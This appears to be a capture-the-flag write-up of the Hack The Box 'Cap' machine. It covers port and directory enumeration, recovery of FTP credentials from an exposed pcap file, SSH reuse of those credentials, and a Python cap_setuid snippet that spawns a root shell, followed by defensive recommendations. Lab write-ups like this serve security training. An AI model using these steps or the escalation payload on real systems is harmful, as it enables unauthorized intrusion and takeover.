# Cap


# Hack The Box – Cap

## Executive Summary

**Cap** is a Linux-based machine that demonstrates how improper privilege management and exposed sensitive network captures can lead to full system compromise.

The attack chain involved:

* Service enumeration
* Access to exposed network capture files (.pcap)
* Extraction of plaintext credentials
* Privilege escalation via misconfigured Linux Capabilities in Python

This machine highlights the importance of secure service configuration, credential protection, and strict privilege control in Linux environments.

---

## 1. Enumeration

A full TCP port scan was performed:

```bash
nmap -Pn -n -p- --min-rate 5000 <IP>
```

Three open ports were identified:

* 21 (FTP)
* 22 (SSH)
* 80 (HTTP)

A targeted service scan followed:

```bash
nmap -p21,22,80 -sSCV -T4 <IP>
```

The HTTP service was prioritized due to its potential attack surface.

---

## 2. Web Enumeration

Directory brute-forcing was performed:

```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

The following endpoints were discovered:

* `/data`
* `/ip`
* `/netstat`
* `/capture`

The `/data` endpoint allowed numeric ID enumeration:

```
http://<IP>/data/0
```

This led to the download of a `.pcap` file containing captured network traffic.

---

## 3. Traffic Analysis

The `.pcap` file was analyzed using Wireshark with the following filter:

```
tcp.port == 21
```

By searching for FTP authentication attempts (`CTRL + F → USER`), plaintext credentials were identified for the user:

```
nathan
```

This demonstrated the risk of using unencrypted FTP, as credentials were transmitted in clear text.

---

## 4. Initial Access

The recovered password was used to authenticate via FTP:

```bash
ftp <IP> 21
```

The `user.txt` flag was retrieved.

The same credentials were then tested over SSH:

```bash
ssh nathan@<IP>
```

SSH access was successful.

---

## 5. Privilege Escalation

To identify potential privilege escalation vectors, Linux capabilities were enumerated:

```bash
getcap -r / 2>/dev/null
```

The following misconfiguration was identified:

```
/usr/bin/python3.8 = cap_setuid+ep
```

This capability allows the Python binary to change the UID of the running process.

Exploitation was straightforward:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

This resulted in a root shell.

---

## 6. Security Impact

This machine demonstrates multiple critical security weaknesses:

1. Public exposure of network capture files.
2. Use of unencrypted FTP.
3. Credential reuse across services.
4. Misconfigured Linux Capabilities on a general-purpose binary.

Abusing `cap_setuid` on Python effectively bypasses privilege separation, resulting in full system compromise.

---

## 7. Technical Conclusion

This scenario reflects realistic attack conditions where:

* Methodical enumeration leads to sensitive data exposure.
* Network traffic analysis reveals critical secrets.
* Misconfigured Linux Capabilities can be as dangerous as SUID misconfigurations.
* Small security oversights can be chained into complete system takeover.

### Defensive Recommendations

* Avoid exposing network captures publicly.
* Replace FTP with encrypted alternatives such as SFTP.
* Audit system capabilities using `getcap`.
* Enforce the principle of least privilege.


